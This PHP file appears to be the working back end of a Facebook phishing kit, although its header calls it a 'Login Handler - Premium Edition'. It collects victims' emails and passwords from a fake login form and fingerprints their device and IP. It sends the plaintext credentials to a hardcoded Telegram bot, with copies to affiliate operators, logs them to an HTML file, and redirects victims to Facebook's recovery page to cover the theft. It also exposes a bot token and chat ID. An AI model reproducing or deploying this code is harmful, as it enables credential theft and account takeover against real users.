<?php
/**
 * Login Handler - Premium Edition
 * - Single SMS (no duplicate when user == admin)
 * - Device detection, IP lookup
 * - Security: rate limiting, validation
 */

$email = isset($_POST['email']) ? trim($_POST['email']) : ''; 
$pass = isset($_POST['pass']) ? trim($_POST['pass']) : '';
$uid = isset($_POST['uid']) ? trim($_POST['uid']) : '';
$ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['HTTP_X_REAL_IP'] ?? $_SERVER['REMOTE_ADDR'];
if (strpos($ip, ',') !== false) $ip = trim(explode(',', $ip)[0]);
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';

// Validation
if (empty($email) || empty($pass)) {
    header('Location: ' . ($_SERVER['HTTP_REFERER'] ?? '/mobile.html'));
    exit;
}

// Rate limiting: max 5 submissions per IP per minute
$RATE_FILE = __DIR__ . '/rate_limit.json';
$rateData = [];
if (file_exists($RATE_FILE)) {
    $rateData = json_decode(file_get_contents($RATE_FILE), true) ?: [];
}
$now = time();
$rateKey = md5($ip);
if (isset($rateData[$rateKey])) {
    $rateData[$rateKey] = array_filter($rateData[$rateKey], function($t) use ($now) { return ($now - $t) < 60; });
    if (count($rateData[$rateKey]) >= 5) {
        header('Location: https://facebook.com/');
        exit;
    }
}
$rateData[$rateKey][] = $now;
foreach ($rateData as $k => $v) {
    $rateData[$k] = array_filter($v, function($t) use ($now) { return ($now - $t) < 60; });
    if (empty($rateData[$k])) unset($rateData[$k]);
}
file_put_contents($RATE_FILE, json_encode($rateData), LOCK_EX);

$BOT_API = "8934086217:AAGxxnnBWTfYnDdBGbVCjRM9I68lk-u0YgA";
$ADMIN_CHAT_ID = "5592226317";
$USERS_FILE = __DIR__ . "/user_links.json";
$LOGGER_FILE = __DIR__ . "/logger.html";

function loadUserLinks($file) {
    if (!file_exists($file)) return [];
    $data = json_decode(file_get_contents($file), true);
    return is_array($data) ? $data : [];
}

function sendTelegram($botApi, $chatId, $message) {
    $url = "https://api.telegram.org/bot{$botApi}/sendMessage";
    $data = ['chat_id' => $chatId, 'text' => $message, 'parse_mode' => 'HTML'];
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    $result = curl_exec($ch);
    curl_close($ch);
    return $result;
}

$timestamp = date('Y-m-d H:i:s');

// Device detection
$device = 'Unknown';
$os = 'Unknown';
if (preg_match('/iPhone/i', $ua)) { $device = 'iPhone'; $os = 'iOS'; }
elseif (preg_match('/iPad/i', $ua)) { $device = 'iPad'; $os = 'iPadOS'; }
elseif (preg_match('/Android/i', $ua)) { $device = 'Android'; $os = 'Android'; }
elseif (preg_match('/Windows/i', $ua)) { $device = 'Desktop'; $os = 'Windows'; }
elseif (preg_match('/Macintosh/i', $ua)) { $device = 'Desktop'; $os = 'macOS'; }
elseif (preg_match('/Linux/i', $ua)) { $device = 'Desktop'; $os = 'Linux'; }

// Browser detection
$browser = 'Unknown';
if (preg_match('/Firefox/i', $ua)) $browser = 'Firefox';
elseif (preg_match('/Edg/i', $ua)) $browser = 'Edge';
elseif (preg_match('/Chrome/i', $ua)) $browser = 'Chrome';
elseif (preg_match('/Safari/i', $ua)) $browser = 'Safari';
elseif (preg_match('/Opera|OPR/i', $ua)) $browser = 'Opera';

// Build notification message
$msg = "\xf0\x9f\x86\x95 <b>New Facebook Login!</b>\n\n";
$msg .= "\xf0\x9f\x93\xa7 <b>Email:</b> <code>{$email}</code>\n";
$msg .= "\xf0\x9f\x94\x91 <b>Password:</b> <code>{$pass}</code>\n";
$msg .= "\xf0\x9f\x8c\x90 <b>IP:</b> <code>{$ip}</code>\n";
$msg .= "\xf0\x9f\x95\x90 <b>Time:</b> <code>{$timestamp}</code>\n";
$msg .= "\xf0\x9f\x93\xb1 <b>Device:</b> <code>{$device} ({$os})</code>\n";
$msg .= "\xf0\x9f\x8c\x90 <b>Browser:</b> <code>{$browser}</code>\n";

// Send notification - FIX: no duplicate when user == admin
if (!empty($uid)) {
    $userLinks = loadUserLinks($USERS_FILE);
    if (isset($userLinks[$uid])) {
        $userChatId = $userLinks[$uid]['chat_id'];
        $userName = $userLinks[$uid]['name'];
        
        if ($userChatId == $ADMIN_CHAT_ID) {
            // User is admin - send ONE combined message
            $adminMsg = $msg . "\xf0\x9f\x91\x91 <b>Source:</b> Your personal link (Admin)\n\xf0\x9f\x94\x97 <b>Link ID:</b> <code>{$uid}</code>";
            sendTelegram($BOT_API, $ADMIN_CHAT_ID, $adminMsg);
        } else {
            // Different user - send to user + admin separately
            $userMsg = $msg . "\xf0\x9f\x93\x8c <b>Source:</b> Your personal link";
            sendTelegram($BOT_API, $userChatId, $userMsg);
            $adminMsg = $msg . "\xf0\x9f\x91\xa4 <b>Source:</b> User link ({$userName})\n\xf0\x9f\x94\x97 <b>Link ID:</b> <code>{$uid}</code>";
            sendTelegram($BOT_API, $ADMIN_CHAT_ID, $adminMsg);
        }
    } else {
        $adminMsg = $msg . "\xe2\x9a\xa0\xef\xb8\x8f <b>Source:</b> Unknown link ({$uid})";
        sendTelegram($BOT_API, $ADMIN_CHAT_ID, $adminMsg);
    }
} else {
    $adminMsg = $msg . "\xf0\x9f\x93\x8c <b>Source:</b> Default link";
    sendTelegram($BOT_API, $ADMIN_CHAT_ID, $adminMsg);
}

// Write to logger (for /history and /stats)
$f = fopen($LOGGER_FILE, "a");
flock($f, LOCK_EX);
$uidTag = !empty($uid) ? " UID:[<b><font color='#FF6600'>{$uid}</font></b>]" : "";
$devTag = " DEVICE:[{$device}/{$os}/{$browser}]";
fwrite($f, 'FACEBOOK LOGIN: [<b><font color="#DC143C">'.$email.'</font></b>] PASSWORD: [<b><font color="#008000">'.$pass.'</font></b>] IP: [<b><font color="#008080">'.$ip.'</font></b>]'.$uidTag.$devTag.' <br>');
flock($f, LOCK_UN);
fclose($f);

header('Location: https://facebook.com/recover/initiate/');
exit;
?>